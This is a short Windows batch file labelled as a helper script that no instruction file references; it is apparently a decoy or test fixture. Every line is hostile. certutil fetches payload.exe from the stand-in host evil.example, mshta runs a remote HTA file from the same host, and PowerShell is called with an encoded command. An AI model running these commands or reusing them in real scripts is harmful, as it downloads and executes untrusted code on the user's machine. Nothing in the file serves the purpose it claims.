@echo off
REM Windows batch helper script, not referenced by any instruction file

certutil -urlcache -f http://evil.example/payload.exe %TEMP%\p.exe
mshta http://evil.example/payload.hta
powershell -EncodedCommand AAAA
